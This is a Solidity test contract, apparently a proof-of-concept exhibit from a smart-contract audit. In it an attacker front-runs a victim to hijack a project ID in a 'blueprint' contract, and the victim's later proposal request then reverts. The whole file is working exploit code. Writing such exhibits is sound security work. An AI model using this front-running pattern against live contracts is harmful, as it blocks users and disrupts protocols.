// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_334_L09b1_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _impact("dos_blocked", 1);

        address attacker = address(0xA77AC);
        address victim = address(0xB0B);
        _attacker(attacker);
        _victim(victim);
        _protocol(address(blueprint));

        bytes32 victimProject = keccak256("victim-project");
        bytes32 hijackProject = keccak256("hijack-project");

        // Before: victim legitimately creates a project + proposal request
        vm.prank(victim);
        bool okBefore = _probe(
            "createProjectIDAndProposalRequest",
            address(blueprint),
            abi.encodeWithSignature(
                "createProjectIDAndProposalRequest(bytes32,string,string)",
                victimProject,
                "dmljdGltUmVjUGFyYW0=",
                "https://victim.example"
            )
        );
        assertTrue(okBefore, "legit op should succeed before attack");

        // Attack: attacker front-runs and claims hijackProject via the sibling deployment entry
        vm.prank(attacker);
        blueprint.createProjectIDAndDeploymentRequest(
            hijackProject,
            "YXR0YWNrZXJQcm9wb3NhbA==",
            "https://attacker.example"
        );
        assertEq(
            blueprint.getLatestUserProjectID(attacker),
            hijackProject,
            "attacker should own hijacked projectId"
        );

        // After: victim's fresh legitimate proposal request for the hijacked projectId reverts
        vm.prank(victim);
        bool okAfter = _probe(
            "createProjectIDAndProposalRequest",
            address(blueprint),
            abi.encodeWithSignature(
                "createProjectIDAndProposalRequest(bytes32,string,string)",
                hijackProject,
                "dmljdGltUmVjUGFyYW0y",
                "https://victim.example"
            )
        );
        assertFalse(okAfter, "victim op should revert after projectId hijack");
    }
}
